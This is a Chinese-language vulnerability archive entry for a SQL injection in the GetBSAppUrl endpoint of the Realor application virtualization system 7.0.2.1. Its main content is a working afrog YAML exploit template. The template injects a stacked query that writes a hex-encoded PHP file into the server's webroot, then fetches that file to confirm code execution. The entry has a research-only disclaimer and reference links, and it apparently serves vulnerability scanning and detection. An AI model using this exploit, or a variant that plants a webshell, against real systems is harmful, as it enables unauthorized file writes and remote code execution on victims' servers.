---
title: 'realor-getbsappurl-sql-inject: 瑞友应用虚拟化系统 GetBSAppUrl SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 瑞友天翼
product: 瑞友应用虚拟化系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-getbsappurl-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/Mx1qVe_Cjb3mgzeHK2WayJRBogdZaQVm2K9ZtGvcfPdvcMhAjcBLAdy96cyT0xNElhwtEnqjlBRqeiuTl7Xcy5XUcdsqAI4JwIr-qzd57XvRhHmM3qO12q-DkJq0J-fFh7pCtzpMdGour74
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%91%9E%E5%8F%8B-%E5%BA%94%E7%94%A8%E8%99%9A%E6%8B%9F%E5%8C%96%E7%B3%BB%E7%BB%9F-GetBSAppUrl-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1926.html
- https://blog.csdn.net/weixin_43263566/article/details/142605377
- https://zone.ci/aliyun/ali_highrisk/10995.html
- https://www.ddpoc.com/DVB-2023-4243.html
- https://0xf4n9x.github.io/realor-tianyi-multiple-sqli2rce.html
- https://github.com/hkxueqi/realor-sql-Injection-exp
- https://cn-sec.com/archives/2741760.html
- https://rivers.chaitin.cn/blog/cq94u010lnechd2449v0
---

# realor-getbsappurl-sql-inject: 瑞友应用虚拟化系统 GetBSAppUrl SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Mx1qVe_Cjb3mgzeHK2WayJRBogdZaQVm2K9ZtGvcfPdvcMhAjcBLAdy96cyT0xNElhwtEnqjlBRqeiuTl7Xcy5XUcdsqAI4JwIr-qzd57XvRhHmM3qO12q-DkJq0J-fFh7pCtzpMdGour74) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：瑞友应用虚拟化系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

瑞友 应用虚拟化系统 GetBSAppUrl方法存在SQL注入漏洞，由于参数传入没有进行过滤导致存在SQL注入，攻击者通过漏洞可以获取数据库敏感信息漏洞影响：瑞友应用虚拟化系统 7.0.2.1"CASMain.XGI?cmd=GetDirApp" && title=="瑞友应用虚拟化系统"

## PoC

```yaml
id: realor-getbsappurl-sql-inject

info:
  name: 瑞友应用虚拟化系统 GetBSAppUrl SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    瑞友 应用虚拟化系统 GetBSAppUrl方法存在SQL注入漏洞，由于参数传入没有进行过滤导致存在SQL注入，攻击者通过漏洞可以获取数据库敏感信息
    漏洞影响：瑞友应用虚拟化系统 7.0.2.1
    "CASMain.XGI?cmd=GetDirApp" && title=="瑞友应用虚拟化系统"
  tags: realor,sqli
  creatd: 2023/07/29

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /index.php?s=/Agent/GetBSAppUrl/AppID/')%3bselect+0x3c3f70687020706870696e666f28293b3f3e+into+outfile+%27C%3a\\Program+Files+(x86)\\RealFriend\\Rap+Server\\WebRoot\\{{randstr}}.php%27%23/123
    expression: response.status == 200 && response.body.bcontains(b'[result]') && response.body.bcontains(b'result=')
  r1:
    request:
      method: GET
      path: /{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_realor-getbsappurl-sql-inject-瑞友应用虚拟化系统-getbsappurl-sql注入.yaml`](../../pocs/2025/2025_realor-getbsappurl-sql-inject-瑞友应用虚拟化系统-getbsappurl-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-getbsappurl-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%91%9E%E5%8F%8B-%E5%BA%94%E7%94%A8%E8%99%9A%E6%8B%9F%E5%8C%96%E7%B3%BB%E7%BB%9F-GetBSAppUrl-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1926.html
- https://blog.csdn.net/weixin_43263566/article/details/142605377
- https://zone.ci/aliyun/ali_highrisk/10995.html
- https://www.ddpoc.com/DVB-2023-4243.html
- https://0xf4n9x.github.io/realor-tianyi-multiple-sqli2rce.html
- https://github.com/hkxueqi/realor-sql-Injection-exp
- https://cn-sec.com/archives/2741760.html
- https://rivers.chaitin.cn/blog/cq94u010lnechd2449v0
